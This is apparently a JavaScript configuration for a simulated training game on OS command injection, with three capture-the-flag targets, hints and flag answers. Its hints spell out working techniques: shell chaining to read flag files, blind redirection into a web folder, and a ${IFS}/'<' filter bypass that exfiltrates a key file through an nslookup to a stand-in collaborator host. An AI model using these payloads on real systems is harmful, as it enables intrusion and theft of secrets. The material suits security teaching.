/**
 * Exploit Playground Configuration: OS Command Injection
 * 3 progressive unassisted targets testing visible chaining, blind redirection,
 * and space/pipe-filtered out-of-band DNS exfiltration.
 */

export const arenaScenarios = [
    {
        id: 'ci-target-1',
        stage: 'TARGET 01',
        name: 'CloudPulse Uptime Monitor',
        domain: 'status.cloudpulse.internal',
        method: 'GET',
        endpointPrefix: '/api/ping?host=',
        defaultInput: '127.0.0.1',
        baseDir: '/bin/sh -c "ping -c 3 [input]"',
        targetFile: 'FLAG{CLOUDPULSE_ROOT_EXEC_8921}',
        missionText: 'This latency checker runs "ping -c 3 [host]" inside /bin/sh and returns its text directly in the HTTP response. Break out of the ping command and print /opt/flag.txt.',
        hints: [
            'First confirm that a shell separator (like ";" or "|") runs a second command after ping.',
            'Remember: to read the contents of a file on Linux, use "cat <path>" rather than just typing the filename.',
            'Chain "cat /opt/flag.txt" after "127.0.0.1" using a shell separator like ";".'
        ],
        hintText: 'Separate "127.0.0.1" from "cat /opt/flag.txt" with a shell operator like ";" or "|".',
        fs: {
            '/opt/flag.txt': 'FLAG{CLOUDPULSE_ROOT_EXEC_8921}',
            '/etc/hostname': 'cloudpulse-node-01'
        },
        evaluate: (rawInput) => {
            const input = String(rawInput || '').trim();
            if (!input) {
                return {
                    blocked: true,
                    reason: '400 Bad Request: host parameter is required.',
                    feedback: 'Enter a host value like 127.0.0.1 first to watch how ping behaves.'
                };
            }

            if (/[;&|\n`]|\$\(/.test(input)) {
                if (/cat(?:\s+|\$\{?IFS\}?|\s*<\s*)\/opt\/flag\.txt/.test(input)) {
                    return {
                        blocked: false,
                        canonical: 'FLAG{CLOUDPULSE_ROOT_EXEC_8921}',
                        output: 'PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.\n64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.031 ms\n\nFLAG{CLOUDPULSE_ROOT_EXEC_8921}',
                        feedback: 'Clean chain! Ping finished and cat /opt/flag.txt printed the flag straight into the response.'
                    };
                }
                if (/whoami/.test(input)) {
                    return {
                        blocked: false,
                        canonical: 'root',
                        output: 'PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.\n\nroot',
                        feedback: 'Your separator worked—you are running as root! Now read /opt/flag.txt instead.'
                    };
                }
                if (/\bls\b/.test(input)) {
                    return {
                        blocked: false,
                        canonical: 'flag.txt',
                        output: 'PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.\n\nflag.txt  healthcheck.sh',
                        feedback: 'Your command ran cleanly and spotted /opt/flag.txt! Print its contents using cat.'
                    };
                }
                return {
                    blocked: false,
                    canonical: '/opt/',
                    output: 'PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.\n\nCommand executed. Now locate and print /opt/flag.txt!',
                    feedback: 'Shell chaining works! Now use cat to read /opt/flag.txt.'
                };
            }

            return {
                blocked: false,
                canonical: 'PING OK',
                output: 'PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.\n64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.028 ms',
                feedback: `ping ran normally on "${input}". Add a shell separator after an IP to launch a second command.`
            };
        }
    },
    {
        id: 'ci-target-2',
        stage: 'TARGET 02',
        name: 'DocuForge PDF Exporter',
        domain: 'exporter.docuforge.internal',
        method: 'POST',
        endpointPrefix: '/api/generate?title=',
        defaultInput: 'Quarterly_Report',
        baseDir: '/bin/sh -c "wkhtmltopdf [input].pdf >/dev/null 2>&1"',
        targetFile: 'FLAG{DOCUFORGE_BLIND_REDIRECT_3342}',
        missionText: 'DocuForge generates PDFs through a shell helper whose output goes straight to /dev/null. Capture /secret/flag.txt into the web-served file /var/www/static/audit.txt so it can be read back.',
        hints: [
            'Remember: wkhtmltopdf fails on invalid inputs, so use a separator like "||" or ";" (not "&&").',
            'Since stdout is sent to /dev/null, timing or file redirection (>) lets you prove execution and read output.',
            'Redirect "cat /secret/flag.txt > /var/www/static/audit.txt" inside your separator pair.'
        ],
        hintText: 'Chain with "||" or ";" and redirect with ">" (cat /secret/flag.txt > /var/www/static/audit.txt).',
        fs: {
            '/var/www/static/audit.txt': 'FLAG{DOCUFORGE_BLIND_REDIRECT_3342}',
            '/secret/flag.txt': 'FLAG{DOCUFORGE_BLIND_REDIRECT_3342}'
        },
        evaluate: (rawInput) => {
            const input = String(rawInput || '').trim();
            if (!input) {
                return {
                    blocked: true,
                    reason: '400 Bad Request: title missing.',
                    feedback: 'Provide a report title or command chain in the input field.'
                };
            }

            if (/^\s*[^;|&]*&&/.test(input)) {
                return {
                    blocked: false,
                    canonical: 'ABORTED_AND',
                    output: 'HTTP/1.1 200 OK\nStatus: PDF Conversion Failed (exit 1); chained command skipped.',
                    feedback: 'Watch exit codes: wkhtmltopdf failed on invalid text, so "&&" skipped your second command! Try ";" or "||".'
                };
            }

            const hasChainer = /[;|\n&]/.test(input);
            const hasRedirectToAudit =
                /cat(?:\s+|\$\{?IFS\}?|\s*<\s*)\/secret\/flag\.txt\s*>{1,2}\s*\/var\/www\/static\/audit\.txt/.test(input);

            if (hasChainer && hasRedirectToAudit) {
                return {
                    blocked: false,
                    canonical: 'FLAG{DOCUFORGE_BLIND_REDIRECT_3342}',
                    output: 'HTTP/1.1 200 OK\nStatus: PDF Conversion Completed\nSimulated Fetch: GET https://exporter.docuforge.internal/static/audit.txt\n\nFLAG{DOCUFORGE_BLIND_REDIRECT_3342}',
                    feedback: 'Nice capture! Redirecting cat /secret/flag.txt into /var/www/static/audit.txt recovered the blind flag!'
                };
            }

            if (hasChainer && /\b(sleep|ping)\b/.test(input)) {
                return {
                    blocked: false,
                    canonical: 'DELAY_OK',
                    output: 'HTTP/1.1 200 OK\nResponse Time: 10,042 ms\n\nPDF Generated successfully. (Blind timing side-channel confirmed! Now redirect /secret/flag.txt into /var/www/static/audit.txt.)',
                    feedback: 'Execution confirmed via 10s timing pause! Now redirect cat /secret/flag.txt into /var/www/static/audit.txt.'
                };
            }

            if (hasChainer && /\/secret\/flag\.txt/.test(input)) {
                return {
                    blocked: false,
                    canonical: 'SILENT',
                    output: 'HTTP/1.1 200 OK\nStatus: PDF Conversion Completed (stdout discarded into /dev/null)',
                    feedback: 'Your command ran, yet /dev/null swallowed stdout! Add "> /var/www/static/audit.txt" to save it to the static folder.'
                };
            }

            return {
                blocked: false,
                canonical: 'OK',
                output: 'HTTP/1.1 200 OK\nStatus: PDF Conversion Completed\nOutput File: /var/www/static/report.pdf',
                feedback: 'Normal PDF job finished silently. Use "||" or ";" and ">" to copy /secret/flag.txt into /var/www/static/audit.txt.'
            };
        }
    },
    {
        id: 'ci-target-3',
        stage: 'TARGET 03',
        name: 'NetProbe Network Gateway',
        domain: 'telemetry.netprobe-global.io',
        method: 'POST',
        endpointPrefix: '/diagnostics/traceroute?ip=',
        defaultInput: '8.8.8.8',
        baseDir: '/bin/sh -c "traceroute [input]" (WAF blocks spaces, tabs & |)',
        targetFile: 'FLAG{NETPROBE_OAST_EXFIL_9918}',
        missionText: 'Final Challenge: A WAF blocks spaces, tabs, and pipe symbols ("|"), and stdout is discarded completely. Exfiltrate the contents of /etc/netprobe.key out-of-band using command substitution and a DNS lookup.',
        hints: [
            'Pipes ("|") are blocked, so pick an allowed separator like ";" or "&" after 8.8.8.8.',
            'Need spaces without spacebar? In POSIX shells, ${IFS} expands to a space, and "<" feeds a file straight into cat (cat</etc/netprobe.key).',
            'Combine ";" + "${IFS}" + "nslookup" + "$(cat</etc/netprobe.key).collaborator.net" so zero spaces or pipes appear!'
        ],
        hintText: 'Use ";" to chain, "${IFS}" instead of spaces, and "<" to feed /etc/netprobe.key into cat inside $(...).',
        fs: {
            '/etc/netprobe.key': 'FLAG{NETPROBE_OAST_EXFIL_9918}'
        },
        evaluate: (rawInput) => {
            const input = String(rawInput || '').trim();
            if (!input) {
                return {
                    blocked: true,
                    reason: '400 Bad Request: ip parameter empty.',
                    feedback: 'Start from an IP address like 8.8.8.8 and attach a shell operator without spaces or pipes.'
                };
            }

            if (/[ \t|]/.test(input)) {
                return {
                    blocked: true,
                    canonical: null,
                    reason: '403 WAF Forbidden: Literal spaces, tabs, and pipe characters ("|") are rejected by NetProbe Edge Firewall.',
                    feedback: 'WAF triggered on whitespace or "|"! Use ";" or "&" instead of pipes, and ${IFS} or "<" instead of spaces.'
                };
            }

            const hasAllowedChainer = /[;&\n]/.test(input);
            const hasOastCmd = /(nslookup|dig|host|curl|wget)/i.test(input);
            const hasSubshellKey = /(?:\$\([^)]*netprobe\.key[^)]*\)|`[^`]*netprobe\.key[^`]*`)/.test(input);

            if (hasAllowedChainer && hasOastCmd && hasSubshellKey) {
                return {
                    blocked: false,
                    canonical: 'FLAG{NETPROBE_OAST_EXFIL_9918}',
                    output: 'HTTP/1.1 200 OK\nTraceroute queued.\n\n[External DNS Listener Monitor]\nCaptured Exfiltrated Subdomain Query:\nFLAG_NETPROBE_OAST_EXFIL_9918.collaborator.net\nDecoded Key: FLAG{NETPROBE_OAST_EXFIL_9918}',
                    feedback: 'Zero spaces, zero pipes, total bypass! Command substitution inside the DNS subdomain exfiltrated /etc/netprobe.key!'
                };
            }

            if (hasAllowedChainer && hasOastCmd) {
                return {
                    blocked: false,
                    canonical: 'OAST_PING',
                    output: 'HTTP/1.1 200 OK\nTraceroute queued.\n\n[External DNS Listener Monitor]\nDNS Query logged—now wrap cat</etc/netprobe.key inside $(...) as the subdomain!',
                    feedback: 'Your outbound DNS lookup reached the listener! Next step: embed $(cat</etc/netprobe.key) before your domain.'
                };
            }

            return {
                blocked: false,
                canonical: 'TRACEROUTE_OK',
                output: 'traceroute to 8.8.8.8 (8.8.8.8), 30 hops max, 60 byte packets\n 1  gateway.netprobe (192.168.1.1)  0.341 ms  0.312 ms\n 2  core1.router (10.0.0.1)  1.205 ms  1.189 ms\n 3  dns.google (8.8.8.8)  8.412 ms  8.390 ms',
                feedback: `Passed the WAF cleanly! Chain with ";" or "&" and use \${IFS} + $(cat</etc/netprobe.key) inside nslookup.`
            };
        }
    }
];
